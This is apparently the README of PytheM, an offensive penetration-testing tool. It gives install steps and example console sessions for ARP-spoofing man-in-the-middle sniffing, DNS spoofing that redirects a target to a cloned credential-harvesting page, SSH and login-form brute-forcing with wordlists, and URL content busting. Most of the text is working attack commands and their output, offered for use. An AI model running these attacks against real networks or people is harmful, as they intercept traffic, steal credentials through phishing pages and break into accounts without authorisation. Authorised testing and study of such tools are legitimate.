#Installation

- $sudo apt-get update

- $sudo apt-get install libasound-dev libjack-jackd2-dev portaudio19-dev python-pyaudio build-essential python-dev libnetfilter-queue-dev libespeak1 libffi-dev libssl-dev

- $sudo git clone https://github.com/m4n3dw0lf/PytheM/

- $cd PytheM

- $sudo pip install -r requirements.txt 

Now you are ready to rock:<br /> 
- $sudo ./pythem

# Examples


##ARP spoofing - Man-in-the-middle HTTP

- commands:
```  
  pythem> set interface
  [+] Enter the interface: wlan0
  pythem> set gateway
  [+] Enter the gateway: 192.168.1.1
  pythem> arpspoof start
  [+] Setting the packet forwarding.
  [+] Iptables redefined.
  [+] ARP spoofing initialized.
  pythem> sniff
  [+] Enter the filter: http
```

##ARP+DNS spoof - fake page redirect to credential harvester

- use SET or any other site cloner to clone the site of your choice and host in the apache2 

- commands:
```
  pythem> set target
  [+] Enter the target(s): 192.168.0.8
  pythem> set interface wlan0
  pythem> set gateway 192.168.0.1
  pythem> arpspoof start
  [+] Setting the packet forwarding.
  [+] Iptables redefined.
  [+] ARP spoofing initialized.
  pythem> dnsspoof start
  [+] Domain to be spoofed: www.google.com
  [+] IP address to be redirected: 192.168.0.6
  [+] DNS spoofing initialized.
  pythem> sniff dns
```

#SSH Brute-Force attack

- commands:
```
  pythem> service ssh start
  pythem> set target 
  [+] Enter the target(s): 127.0.0.1
  pythem> set file wordlist.txt
  pythem> brute-force ssh
  [+] Enter the username to bruteforce: anon123
```

## Web page formulary brute-force

- First get the source of the web page formulary and get the id= value of the login and password.
- Show the redirect results of the attempt so if goes to a different page may have worked.

- commands:
```
  pythem> set target http://127.0.0.1/
  pythem> set file
  [+] Enter the path to the file: wordlist.txt
  pythem> brute-force webform
  [+] Brute-Form authentication initialized.

  [+] Enter the input id of the username box: vSIS_ID
  [+] Enter the input id of the password box: vSIS_PASS
  [+] Enter the username to brute-force the formulary: root
```

##URL content buster

- commands:
```
  pythem> set target
  [+] Enter the target(s): http://testphp.vulnweb.com/index.php?id=
  pythem> set file 1to100.txt
  pythem> brute-force url
  [+] Content URL bruter initialized.
```
